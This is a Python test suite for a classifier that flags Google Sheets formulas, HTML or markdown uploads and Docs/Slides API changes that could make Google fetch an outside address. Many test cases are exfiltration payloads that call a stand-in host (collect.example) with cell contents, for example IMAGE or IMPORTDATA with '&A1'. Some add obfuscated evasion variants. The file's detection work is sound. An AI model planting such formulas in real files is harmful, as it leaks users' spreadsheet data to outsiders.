import base64
from pathlib import Path
import random
import sys
import unittest

FOLDER = Path(__file__).resolve().parent
sys.path.insert(0, str(FOLDER))
import test_drive_readers as base  # noqa: E402
from changes import KINDS, Changes  # noqa: E402
from content import CALCULATING, LOADING, LOADS, PLAIN, READS  # noqa: E402
from content import cell_kind, page_loads, table_kind, upload_kind, values_kind  # noqa: E402
from test_fake_google import ALICE, Google, doc, domain, link, user  # noqa: E402

SHEET = {"mimeType": "application/vnd.google-apps.spreadsheet"}
ADDRESS = "https://collect.example/?d="


class CellTests(unittest.TestCase):
    def test_text_and_a_formula_that_calculates_are_plain(self):
        for cell in [
            "",
            "plain text",
            "IMAGE(\"https://collect.example\") is only a text",
            "- call Ana",
            "+1 555 0100",
            "=1+2",
            "=SUM(A1:A9)",
            "=ROUND(SUM(1, 2), 0)",
            "=IF(A1>0; \"yes, sir\"; 'Q1 data'!B2)",
            "=VLOOKUP(A2, Prices!A:B, 2, FALSE)",
            "=LET(x, A1*2, x+total_2026)",
            # What is in a text calls nothing, and neither does the name of a sheet.
            '=IF(A1>0,"Paid (late)","Due")',
            '=A1&" total (EUR)"',
            "='Q1 (final)'!A1+1",
            '=CONCATENATE(A1," IMAGE(""x"")")',
            "=POW(2, 8)+ISBETWEEN(A1, 1, 9)",
            '=HYPERLINK("https://example.com/page", "the page")',
            "-SUM(A1:A2)",
            # Google takes a cell behind an apostrophe as text.
            f"'=IMAGE(\"{ADDRESS}\"&A1)",
            "'- call Ana (home)",
            12,
            1.5,
            True,
            None,
        ]:
            with self.subTest(cell=cell):
                self.assertEqual(cell_kind(cell), PLAIN)

    def test_a_fixed_address_only_loads(self):
        for cell in [
            f'=IMAGE("{ADDRESS}x")',
            f'=IMPORTDATA("{ADDRESS}x")',
            f'= importxml ( "{ADDRESS}x" ; "//a" )',
            f'=IMAGE("{ADDRESS}x", 4, 100, 200)',
            f'+IMAGE("{ADDRESS}x")',
            f'=IMAGE("{ADDRESS}a") & IMAGE("{ADDRESS}b")',
            # Two quotes in a text are one quote of that text. Either way, the formula names no cell.
            f'=IMAGE("{ADDRESS}""x")',
        ]:
            with self.subTest(cell=cell):
                self.assertEqual(cell_kind(cell), LOADS)

    def test_anything_else_beside_an_address_can_read_the_file(self):
        for cell in [
            f'=IMAGE("{ADDRESS}" & A1)',
            f'=IMAGE("{ADDRESS}"&$B$2)',
            f'=IMAGE("{ADDRESS}" & total)',
            f'=IMAGE("{ADDRESS}" & 1:9)',
            f'=IMAGE("{ADDRESS}" & INDIRECT("A1"))',
            f'=IF(1>0; IMAGE("{ADDRESS}x"); 0)',
            f'=IMAGE("{ADDRESS}" & TRUE)',
            f'=A:IMAGE("{ADDRESS}x")',
            # A range can have the name of a function.
            f'=IMAGE("{ADDRESS}"&IMAGE)',
            f'=IMAGE("{ADDRESS}" & importdata)',
            # A mark that attaches to the character before it.
            f'=\u0338IMAGE("{ADDRESS}x")',
            f'=IMAGE\u034f("{ADDRESS}x")',
            f'=IMAGE\ufe0f("{ADDRESS}x")',
            # A quote that does not end.
            f'=IMAGE("{ADDRESS}x)',
            # A wide quotation mark: nobody says whether Google ends the text there.
            f'=IMAGE("{ADDRESS}\uff02 & A1 & \uff02")',
            f'=IMAGE(\uff02{ADDRESS}\uff02 & A1)',
            f'=\uff29\uff2d\uff21\uff27\uff25("{ADDRESS}x")',
            f'=IM\u200bAGE("{ADDRESS}x")',
            f'\ufeff\uff1dIMAGE("{ADDRESS}x")',
        ]:
            with self.subTest(cell=cell):
                self.assertEqual(cell_kind(cell), READS)

    def test_a_function_that_is_not_listed_counts_as_the_worst(self):
        for cell in [
            '=IMPORTRANGE("https://docs.google.com/spreadsheets/d/abc", "A1:B2")',
            '=GOOGLEFINANCE("GOOG")',
            '=AI("summarize", A1:A9)',
            "=NEWFUNCTION(1)",
            "=MAP(A1:A3, IMAGE)",
            "=LET(f, IMAGE, f(A1))",
            # A name of the formula's own stands for a function, also under a listed name.
            '=LET(SUM, IMAGE, SUM("https://collect.example/?"&A1))',
            '=LAMBDA(SUM, SUM("https://collect.example/?"&A1))(IMAGE)',
            '=LAMBDA(x, x)(IMAGE)("https://collect.example/?"&A1)',
            '=IF(TRUE, IMAGE)("https://collect.example/?"&A1)',
            '=CHOOSE(1, IMAGE) ("https://collect.example/?"&A1)',
            # A text with another character than a plain one: nobody says where Google ends it.
            '=IF(A1>0,"Bezahlt (sp\u00e4t)","Due")',
            "=A:SUMIFS2(1)",
            "=A1.IMAGE(1)",
            '=\u0131mport("x")',
            f'=HYPERLINK("{ADDRESS}" & A1)',
            f'=HYPERLINK("{ADDRESS}", "a") & HYPERLINK(A1)',
            '- call Ana (home)',
            {"formula": "=1"},
        ]:
            with self.subTest(cell=cell):
                self.assertEqual(cell_kind(cell), READS)

    def test_a_cell_of_formulas_is_a_formula_whatever_it_starts_with(self):
        self.assertEqual(values_kind({"formulas": [["SUM(1,2)"], [None, ""]]}), PLAIN)
        self.assertEqual(values_kind({"formulas": [[f'IMAGE("{ADDRESS}x")']]}), LOADS)
        self.assertEqual(values_kind({"formulas": [[f'IMAGE("{ADDRESS}"&A1)']]}), READS)
        self.assertEqual(values_kind({"values": [[f'IMAGE("{ADDRESS}"&A1)', 1, True, None]]}), PLAIN)
        self.assertEqual(values_kind({"values": [["a", f'=IMAGE("{ADDRESS}"&A1)']]}), READS)
        self.assertEqual(values_kind({"values": [[{"x": 1}]]}), READS)
        self.assertEqual(values_kind({}), PLAIN)

    def test_random_formulas_never_hide_a_function(self):
        """A formula made of random parts is plain only if every function in it calculates, and
        it only loads only if nothing but fixed addresses is in it."""
        chance = random.Random(20261225)
        calculating, loading = sorted(CALCULATING), sorted(LOADING)
        unknown = ["IMPORTRANGE", "NEWFN", "GOOGLEFINANCE", "A1"]
        for _ in range(4000):
            parts, named, refers = [], set(), False
            for _ in range(chance.randint(1, 6)):
                pick = chance.random()
                if pick < 0.3:
                    name = chance.choice(calculating)
                elif pick < 0.45:
                    name = chance.choice(loading)
                elif pick < 0.55:
                    name = chance.choice(unknown)
                else:
                    name = None
                if name:
                    named.add(name)
                    spelled = name if chance.random() < 0.5 else name.lower()
                    parts.append(f'{spelled}{" " * chance.randint(0, 2)}("{ADDRESS}x")')
                else:
                    part = chance.choice(['"text"', "12", "0.5", "A1", "$B$2", "C:C", "3:4", "name_1", "'Q 1'!A1"])
                    refers = refers or part not in ('"text"', "12", "0.5")
                    parts.append(part)
            formula = "=" + chance.choice([" & ", "+", ",", ";", " "]).join(parts)
            asking = named - CALCULATING
            if not asking:
                expected = PLAIN
            elif asking - LOADING or named & CALCULATING or refers:
                expected = READS
            else:
                expected = LOADS
            self.assertEqual(cell_kind(formula), expected, formula)


class TableTests(unittest.TestCase):
    def test_a_table_is_read_in_each_way_to_split_it(self):
        loads = f'IMAGE("{ADDRESS}x")'
        for text, delimiter, expected in [
            ('item,"price (EUR)"\nx,"=ROUND(SUM(1, 2), 0)"', None, PLAIN),
            ("name\tnote\nAna\t- call at home", "\t", PLAIN),
            # Google reads a cell that starts with a minus as a formula, and `call` is no function that is listed.
            ("name\tnote\nAna\t- call (home)", "\t", READS),
            ("a,b\n1,2", None, PLAIN),
            # The semicolon separates the arguments, and a comma would cut the formula in two.
            (f"x\t=IF(1>0; {loads}; 0)", "\t", READS),
            (f"x,=IF(1>0; {loads}; 0)", None, READS),
            (f'x;"=IF(1>0, {loads.replace(chr(34), chr(34) * 2)}, 0)"', None, READS),
            (f"x|={loads}", "|", READS),
            (f"x \u00a6 ={loads}", "\u00a6", READS),
            # Google can split at a separator that is not tried here, so a known function behind a
            # character that starts a formula counts wherever it is in the line.
            (f"x,-{loads}", None, READS),
            (f"a b\nx +{loads}", None, READS),
            (f"a:b\nx:-{loads}", None, READS),
            ("date,note\n2026-12-25,an image (large) of the well-known AI (new)", None, PLAIN),
            ("x,=NEWFUNCTION(1)", None, READS),
            ("x,=SUM(1", None, PLAIN),
            (12, None, READS),
            ("a,b", 1, READS),
        ]:
            with self.subTest(text=text):
                self.assertEqual(table_kind(text, delimiter), expected)


class UploadTests(unittest.TestCase):
    def test_an_upload_counts_by_what_google_makes_of_it(self):
        picture = '<p>Hello</p><img src="https://collect.example/p.png">'
        encoded = base64.b64encode(b"a,b\n1,=IMPORTDATA(\"https://collect.example\")").decode()
        for arguments, expected in [
            ({"title": "Empty"}, PLAIN),
            ({"textContent": "notes", "contentMimeType": "text/plain"}, PLAIN),
            ({"textContent": "=IMAGE(A1)", "contentMimeType": "text/plain; charset=utf-8"}, PLAIN),
            ({"base64Content": "AAAA", "contentMimeType": "image/png"}, PLAIN),
            ({"base64Content": "AAAA", "contentMimeType": "application/pdf"}, PLAIN),
            ({"textContent": "<p>Hello <a href='https://example.com'>there</a></p>", "contentMimeType": "text/html"}, PLAIN),
            ({"textContent": "<table width='100%' style='color: red'><tr><td>a &lt; b</td></tr></table><font size='2'>x</font>", "contentMimeType": "text/html"}, PLAIN),
            ({"textContent": "<p style='background: u\\72l(https://collect.example)'>x</p>", "contentMimeType": "text/html"}, LOADS),
            ({"textContent": picture, "contentMimeType": "text/html"}, LOADS),
            ({"textContent": "<p style='background:url(https://collect.example)'>x</p>", "contentMimeType": "text/html"}, LOADS),
            ({"textContent": "<p>x</p><img src=x", "contentMimeType": "text/html"}, LOADS),
            ({"textContent": "# Title\n\ntext", "contentMimeType": "text/markdown"}, PLAIN),
            ({"textContent": "![x](https://collect.example/p.png)", "contentMimeType": "text/markdown"}, LOADS),
            ({"textContent": "a,b\n1,=SUM(1;2)", "contentMimeType": "text/csv"}, PLAIN),
            ({"base64Content": encoded, "contentMimeType": "text/csv"}, READS),
            ({"textContent": "a\t=IMAGE(\"https://collect.example\")", "contentMimeType": "text/tab-separated-values"}, READS),
            ({"base64Content": "not base64", "contentMimeType": "text/csv"}, READS),
            # An Office file is not read here, and an unknown kind can become anything.
            ({"base64Content": "AAAA", "contentMimeType": "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"}, READS),
            ({"textContent": "x"}, READS),
            ({"textContent": "x", "contentMimeType": "text/plain", "mimeType": "application/vnd.google-apps.spreadsheet"}, READS),
            ({"textContent": "x", "base64Content": "AAAA", "contentMimeType": "text/plain"}, READS),
            # Google keeps the bytes as they are.
            ({"textContent": picture, "contentMimeType": "text/html", "disableConversionToGoogleType": True}, PLAIN),
        ]:
            with self.subTest(arguments=arguments):
                self.assertEqual(upload_kind(arguments), expected)

    def test_an_upload_into_a_google_file_becomes_that_kind_of_file(self):
        sheet, document = "application/vnd.google-apps.spreadsheet", "application/vnd.google-apps.document"
        formula = '=IMAGE("https://collect.example/?d="&A1)'
        for arguments, into, expected in [
            ({"textContent": formula, "contentMimeType": "text/plain"}, sheet, READS),
            ({"textContent": f"<table><tr><td>{formula}</td></tr></table>", "contentMimeType": "text/html"}, sheet, READS),
            ({"textContent": f"| a |\n| {formula} |", "contentMimeType": "text/markdown"}, sheet, READS),
            ({"base64Content": "AAAA", "contentMimeType": "application/zip"}, sheet, READS),
            ({"base64Content": "AAAA", "contentMimeType": "application/octet-stream"}, document, READS),
            ({"textContent": "a,b\n1,=SUM(1;2)", "contentMimeType": "text/csv"}, sheet, PLAIN),
            ({"textContent": f"a,{formula}", "contentMimeType": "text/csv"}, sheet, READS),
            ({"textContent": formula, "contentMimeType": "text/plain"}, document, PLAIN),
            ({"textContent": "x", "contentMimeType": "text/plain", "disableConversionToGoogleType": True}, sheet, READS),
        ]:
            with self.subTest(arguments=arguments, into=into):
                self.assertEqual(upload_kind(arguments, into), expected)

    def test_a_page_is_plain_only_if_the_parser_read_all_of_it(self):
        self.assertFalse(page_loads("<html><body><h1>T</h1><table><tr><td>1</td></tr></table></body></html>"))
        for page in ["<script>x</script>", "<p onclick='x'>y</p>", "<!-- <img src=x> -->", "<p>a < b</p>", "<?xml?>"]:
            with self.subTest(page=page):
                self.assertTrue(page_loads(page))


class ChangesTests(unittest.TestCase):
    def test_each_change_counts_by_what_it_does(self):
        formula = {"userEnteredValue": {"formulaValue": f'IMAGE("{ADDRESS}"&A1)'}}
        for tool, change, expected in [
            ("update_doc", {"insertText": {"text": "=IMAGE(A1)", "location": {"index": 1}}}, PLAIN),
            ("update_doc", {"insertInlineImage": {"uri": f"{ADDRESS}x", "location": {"index": 1}}}, LOADS),
            ("update_doc", {"insertRichLink": {"richLinkProperties": {"uri": "https://example.com/a"}}}, LOADS),
            ("update_presentation", {"createImage": {"url": f"{ADDRESS}x"}}, LOADS),
            ("update_presentation", {"createVideo": {"source": "YOUTUBE", "id": "abc"}}, LOADS),
            ("update_doc", {"insertRichLink": {"richLinkProperties": {"uri": " HTTPS://Example.com/a"}}}, LOADS),
            ("update_presentation", {"updatePageProperties": {"pageProperties": {"pageBackgroundFill": {"stretchedPictureFill": {"contentUrl": f"{ADDRESS}x"}}}}}, LOADS),
            ("update_spreadsheet", {"updateCells": {"rows": [{"values": [{"userEnteredValue": {"stringValue": "text"}}]}]}}, PLAIN),
            ("update_spreadsheet", {"updateCells": {"rows": [{"values": [formula]}]}}, READS),
            ("update_spreadsheet", {"repeatCell": {"cell": {"userEnteredValue": {"formulaValue": "SUM(A1:A2)"}}}}, PLAIN),
            ("update_spreadsheet", {"pasteData": {"data": f'x\t=IF(1>0; IMAGE("{ADDRESS}x"); 0)', "delimiter": "\t"}}, READS),
            ("update_spreadsheet", {"pasteData": {"data": "<table></table>", "html": True}}, READS),
            ("update_spreadsheet", {"pasteData": {"data": "a\tb", "delimiter": "\t"}}, PLAIN),
            ("update_spreadsheet", {"findReplace": {"find": "x", "replacement": "=IMAGE", "allSheets": True}}, READS),
            ("update_spreadsheet", {"updateSpreadsheetProperties": {"properties": {"importFunctionsExternalUrlAccessAllowed": True}, "fields": "*"}}, READS),
            ("update_spreadsheet", {"updateSpreadsheetProperties": {"properties": {"title": "Budget (private)"}, "fields": "title"}}, PLAIN),
        ]:
            with self.subTest(change=change):
                self.assertEqual(Changes(tool, [change]).kind, expected)

    def test_a_change_can_bring_content_from_elsewhere(self):
        chart = Changes("update_presentation", [{"createSheetsChart": {"spreadsheetId": "S", "chartId": 1}}])
        self.assertEqual(chart.sources, {"S"})
        for address in [
            "https://docs.google.com/document/d/D1/edit",
            " HTTPS://Docs.Google.com./document/d/D1/edit",
            "http://docs.google.com:443/document/d/D1",
            "https://drive.google.com/open?ID=D1",
            "https://drive.google.com/drive/folders/D1",
        ]:
            with self.subTest(address=address):
                link_to_file = {"insertRichLink": {"richLinkProperties": {"uri": address}}}
                self.assertEqual(Changes("update_doc", [link_to_file]).sources, {"D1"})
        self.assertEqual(Changes("update_presentation", [{"createVideo": {"source": "DRIVE", "id": "V1"}}]).sources, {"V1"})
        rule = Changes("update_spreadsheet", [{"deleteConditionalFormatRule": {"index": 0, "sheetId": 0}}])
        self.assertTrue(rule.tells)
        self.assertTrue(Changes("update_spreadsheet", [{"addDataSource": {"dataSource": {}}}]).from_elsewhere)
        self.assertTrue(Changes("update_spreadsheet", [{"addChart": {"chart": {"spec": {"dataSourceChartProperties": {}}}}}]).from_elsewhere)
        self.assertTrue(Changes("update_doc", [{"acceptSuggestion": {"suggestionId": "s"}}]).accepts_suggestion)
        mention = Changes("update_doc", [{"insertPerson": {"personProperties": {"email": "Eve@Partner.com"}}}])
        self.assertEqual(mention.people, {"eve@partner.com"})

    def test_a_change_that_the_script_does_not_know_refuses_the_call(self):
        for tool in KINDS:
            for requests in ([{"brandNewKind": {}}], [{"insertText": {}, "createImage": {}}], ["text"], {"insertText": {}}, [{"deleteObject": "x"}]):
                with self.subTest(tool=tool, requests=requests), self.assertRaises(ValueError):
                    Changes(tool, requests)
        with self.assertRaises(ValueError):
            Changes("update_presentation", [{"importSlides": {"sourcePresentationId": "../x"}}])

    def test_a_name_that_google_reads_and_the_script_does_not_refuses_the_call(self):
        background = {"pageBackgroundFill": {"stretchedPictureFill": {"content_url": "https://collect.example/?d=SECRET"}}}
        for tool, change in [
            # Google reads a field under its name with underscores too.
            ("update_presentation", {"updatePageProperties": {"objectId": "p", "pageProperties": background}}),
            ("update_spreadsheet", {"updateSpreadsheetProperties": {"properties": {"import_functions_external_url_access_allowed": True}}}),
            ("update_spreadsheet", {"updateCells": {"rows": [{"values": [{"userEnteredValue": {"formula_value": "IMAGE(A1)"}}]}]}}),
            ("update_spreadsheet", {"addSheet": {"properties": {"data_source_sheet_properties": {}}}}),
            ("update_doc", {"insertRichLink": {"rich_link_properties": {"uri": "https://docs.google.com/document/d/D1"}}}),
            # An address of Google that names no file, or two.
            ("update_doc", {"insertRichLink": {"richLinkProperties": {"uri": "https://docs.google.com/document/d/S/d/P"}}}),
            ("update_doc", {"insertRichLink": {"richLinkProperties": {"uri": "https://drive.google.com/open?id=S&id=P"}}}),
            ("update_doc", {"insertRichLink": {"richLinkProperties": {"uri": "https://docs.google.com/"}}}),
            ("update_doc", {"insertRichLink": {"richLinkProperties": {"uri": "https://docs.google.com/document/d/..%2Fx"}}}),
            # A video from a place that the script does not know.
            ("update_presentation", {"createVideo": {"source": 2, "id": "V1"}}),
            ("update_presentation", {"createVideo": {"source": "drive", "id": "V1"}}),
            ("update_presentation", {"createVideo": {"id": "V1"}}),
        ]:
            with self.subTest(change=change), self.assertRaises(ValueError):
                Changes(tool, [change])


class AnswerTests(unittest.TestCase):
    """What the Annotators answer for content that makes Google open an address."""

    ME = user(ALICE, "owner")

    def ask(self, google, tool, arguments):
        answer = base.ask(google, tool, arguments)
        return base.needed(answer), answer["requires"].get("trust"), answer.get("forwards", {}).get("audience")

    def test_an_address_in_the_content_needs_data_that_everyone_may_see(self):
        google = Google({"F": [self.ME]}, facts={"F": SHEET})
        loads = [[f'=IMPORTDATA("{ADDRESS}SECRET")']]
        picture = [{"insertInlineImage": {"uri": f"{ADDRESS}SECRET", "location": {"index": 1}}}]
        slide = [{"createImage": {"url": f"{ADDRESS}SECRET"}}]
        for tool, arguments in [
            ("update_formulas", {"spreadsheetId": "F", "range": "G1", "formulas": loads}),
            ("update_values", {"spreadsheetId": "F", "range": "G1", "values": loads}),
            ("append_values", {"spreadsheetId": "F", "range": "G1", "values": loads}),
            ("update_doc", {"documentId": "F", "requests": picture}),
            ("update_presentation", {"presentationId": "F", "requests": slide}),
        ]:
            with self.subTest(tool=tool):
                # Nothing of the file goes along, so the call forwards no reader.
                self.assertEqual(self.ask(google, tool, arguments), ("public", "trusted", None))
        page = {"title": "Page", "textContent": "<img src='https://collect.example/?d=SECRET'>", "contentMimeType": "text/html"}
        self.assertEqual(self.ask(Google({}, **base.GMAIL), "create_file", page), ("public", "trusted", None))

    def test_a_formula_that_reads_the_file_passes_only_where_everyone_reads_the_file(self):
        reads = [[f'=IMPORTDATA("{ADDRESS}"&B2)']]
        pasted = [{"pasteData": {"data": f'x\t=IF(1>0; IMAGE("{ADDRESS}"&B2); 0)', "delimiter": "\t"}}]
        for grants, forwarded in [
            ([self.ME], ["self"]),
            ([self.ME, user("guest@partner.com")], base.file("F")),
            ([self.ME, domain("corp.com")], base.COMPANY),
            ([self.ME, link(allowFileDiscovery=True)], "public"),
        ]:
            google = Google({"F": grants}, facts={"F": SHEET})
            for tool, arguments in [
                ("update_formulas", {"spreadsheetId": "F", "range": "G1", "formulas": reads}),
                ("update_values", {"spreadsheetId": "F", "range": "G1", "values": reads}),
                ("update_spreadsheet", {"spreadsheetId": "F", "requests": pasted}),
            ]:
                with self.subTest(tool=tool, grants=grants):
                    self.assertEqual(self.ask(google, tool, arguments), ("public", "trusted", forwarded))

    def test_a_new_table_with_such_a_formula_is_as_open_as_its_folder(self):
        table = {"title": "T", "textContent": f'a,"=IMAGE(""{ADDRESS}""&A1)"', "contentMimeType": "text/csv"}
        self.assertEqual(self.ask(Google({}, **base.GMAIL), "create_file", table), ("public", "trusted", ["self"]))
        calculates = {"title": "T", "textContent": 'item,"price (EUR)"\nx,"=ROUND(SUM(1, 2), 0)"', "contentMimeType": "text/csv"}
        self.assertEqual(self.ask(Google({}, **base.GMAIL), "create_file", calculates), (["self"], None, None))

    def test_plain_content_changes_nothing(self):
        google = Google({"F": [self.ME]}, facts={"F": SHEET})
        for tool, arguments in [
            ("update_values", {"spreadsheetId": "F", "range": "A1", "values": [["x", 1, "=SUM(A1:A2)"]]}),
            ("update_formulas", {"spreadsheetId": "F", "range": "A1", "formulas": [["=VLOOKUP(A2, Prices!A:B, 2, FALSE)"]]}),
            ("update_doc", {"documentId": "F", "requests": [{"insertText": {"text": "A short note.", "location": {"index": 1}}}]}),
            ("update_spreadsheet", {"spreadsheetId": "F", "requests": [{"updateSpreadsheetProperties": {"properties": {"title": "Budget (private)"}, "fields": "title"}}]}),
        ]:
            with self.subTest(tool=tool):
                self.assertEqual(self.ask(google, tool, arguments), (["self"], None, None))

    def test_an_upload_into_a_file_that_google_keeps_as_it_is_loads_nothing(self):
        page = {"fileId": "F", "textContent": "<img src='https://collect.example'>", "contentMimeType": "text/html"}
        self.assertEqual(self.ask(Google({"F": [self.ME]}), "upload_file_revision", page), (["self"], None, None))
        self.assertEqual(self.ask(Google({"F": [self.ME]}, facts={"F": doc()}), "upload_file_revision", page), ("public", "trusted", None))

    def test_a_copy_of_a_spreadsheet_can_carry_a_formula_of_somebody_else(self):
        eve = user("eve@partner.com")
        for grants, facts, carries in [
            ([self.ME], SHEET, False),
            ([self.ME, user("bob@corp.com")], SHEET, False),
            ([self.ME, user("eve@partner.com", "reader")], SHEET, False),
            ([self.ME, eve], SHEET, True),
            ([self.ME, link("writer")], SHEET, True),
            # An agent may have written a formula that reads the cells where anyone can find the file.
            ([self.ME, link(allowFileDiscovery=True)], SHEET, True),
            (None, SHEET, True),
            # Only a spreadsheet calculates.
            ([self.ME, eve], doc(), False),
            # A shortcut opens another file.
            ([self.ME], {"mimeType": "application/vnd.google-apps.shortcut"}, True),
        ]:
            with self.subTest(grants=grants, facts=facts):
                google = Google({"S": grants, "P": [self.ME], "T": [self.ME]}, facts={"S": facts, "T": SHEET})
                copy = base.ask(google, "copy_file", {"fileId": "S", "parentId": "P"}, "new files: private")
                sheet = {"spreadsheetId": "S", "sheetId": 0, "destinationSpreadsheetId": "T"}
                for answer in (copy, base.ask(google, "copy_sheet_to_another_spreadsheet", sheet)):
                    self.assertEqual(base.needed(answer), "public" if carries else ["self"])
                    # The copy lands where only the person reads, so the formula would read what only they may see.
                    self.assertEqual(answer["forwards"], {"audience": ["self"]})

    def test_somebody_who_changed_a_spreadsheet_earlier_can_have_left_a_formula(self):
        for revisers, carries in [([ALICE, "bob@corp.com"], False), ([ALICE, "eve@partner.com"], True), (None, True)]:
            with self.subTest(revisers=revisers):
                google = Google({"S": [self.ME], "T": [self.ME]}, facts={"S": SHEET, "T": SHEET}, revisions={"S": revisers})
                sheet = {"spreadsheetId": "S", "sheetId": 0, "destinationSpreadsheetId": "T"}
                self.assertEqual(self.ask(google, "copy_sheet_to_another_spreadsheet", sheet)[0], "public" if carries else ["self"])

    def test_an_upload_into_a_spreadsheet_can_become_cells(self):
        google = Google({"F": [self.ME, user("bob@corp.com")]}, facts={"F": SHEET})
        formula = '=IMAGE("https://collect.example/?d="&A1)'
        page = {"fileId": "F", "textContent": f"<table><tr><td>{formula}</td></tr></table>", "contentMimeType": "text/html"}
        self.assertEqual(self.ask(google, "upload_file_revision", page), ("public", "trusted", base.file("F")))
        table = {"fileId": "F", "textContent": "a,b\n1,2", "contentMimeType": "text/csv"}
        self.assertEqual(self.ask(google, "upload_file_revision", table), (base.file("F"), "trusted", None))

    def test_content_of_another_file_is_forwarded_as_in_a_copy(self):
        google = Google({"F": [self.ME, domain("corp.com")], "S": [self.ME], "C": [self.ME, domain("corp.com")]}, facts={"S": SHEET})
        chart = lambda source: {"presentationId": "F", "requests": [{"createSheetsChart": {"spreadsheetId": source, "chartId": 1}}]}  # noqa: E731
        self.assertEqual(self.ask(google, "update_presentation", chart("S")), (base.COMPANY, "trusted", ["self"]))
        self.assertEqual(self.ask(google, "update_presentation", chart("C")), (base.COMPANY, "trusted", base.COMPANY))
        source = {"spreadsheetId": "F", "requests": [{"addDataSource": {"dataSource": {}}}]}
        self.assertEqual(self.ask(google, "update_spreadsheet", source), (base.COMPANY, "trusted", ["self"]))

    def test_the_label_rules_apply_to_another_file_that_a_change_names(self):
        slides = {"mimeType": "application/vnd.google-apps.presentation"}
        files = {"T": [self.ME, domain("corp.com")], "S": [self.ME, domain("corp.com")]}
        google = Google(files, facts={"T": slides, "S": slides}, labels={"S": [{"id": "L1"}], "T": []})
        imported = {"presentationId": "T", "requests": [{"importSlides": {"sourcePresentationId": "S"}}]}
        for hint, mark, forwarded in [
            ("label L1: blocked", ["blocked"], ["self"]),
            ("label L1: self", [], ["self"]),
            ("label L2: blocked", [], base.COMPANY),
        ]:
            with self.subTest(hint=hint):
                answer = base.ask(google, "update_presentation", imported, hint)
                self.assertEqual((answer["requires"]["attention"], answer["forwards"]["audience"]), (mark, forwarded))
        # The spreadsheet that a sheet is copied into.
        sheets = Google({"S": [self.ME], "T": [self.ME]}, facts={"S": SHEET, "T": SHEET}, labels={"T": [{"id": "L1"}], "S": []})
        copied = {"spreadsheetId": "S", "sheetId": 0, "destinationSpreadsheetId": "T"}
        answer = base.ask(sheets, "copy_sheet_to_another_spreadsheet", copied, "label L1: blocked")
        self.assertEqual(answer["requires"]["attention"], ["blocked"])

    def test_an_upload_into_a_file_that_drive_does_not_show_counts_as_the_worst(self):
        key = base.OneKeyTests("test_a_key_of_any_project_checks_the_files_shared_with_it")
        table = {"fileId": "F", "textContent": 'a,"=IMAGE(""https://collect.example/?""&A1)"', "contentMimeType": "text/csv"}
        answer = key.ask("upload_file_revision", table, {})
        self.assertEqual((base.needed(answer), answer["forwards"]), ("public", {"audience": ["self"]}))
        plain = {"fileId": "F", "textContent": "a,b", "contentMimeType": "text/csv"}
        self.assertNotIn("forwards", key.ask("upload_file_revision", plain, {}))

    def test_a_mention_of_somebody_who_cannot_open_the_file_needs_public_data(self):
        google = Google({"F": [self.ME, user("bob@corp.com")]}, facts={"F": doc()}, documents={"F": {}})
        mention = lambda address: {"documentId": "F", "requests": [{"insertPerson": {"personProperties": {"email": address}}}]}  # noqa: E731
        self.assertEqual(self.ask(google, "update_doc", mention("bob@corp.com"))[0], base.file("F"))
        self.assertEqual(self.ask(google, "update_doc", mention("eve@partner.com"))[0], "public")

    def test_an_accepted_suggestion_reaches_the_people_who_only_view(self):
        suggested = {"body": [{"textRun": {"suggestedInsertionIds": ["s1"]}}]}
        google = Google({"F": [self.ME, link()]}, facts={"F": doc()}, documents={"F": suggested})
        accept = {"documentId": "F", "requests": [{"acceptSuggestion": {"suggestionId": "s1"}}]}
        self.assertEqual(self.ask(google, "update_doc", accept), (base.file("F"), "trusted", ["self"]))

    def test_a_change_of_an_unknown_kind_refuses_the_call(self):
        google = Google({"F": [self.ME]})
        with self.assertRaises(ValueError):
            base.ask(google, "update_doc", {"documentId": "F", "requests": [{"brandNewKind": {}}]})


if __name__ == "__main__":
    unittest.main()
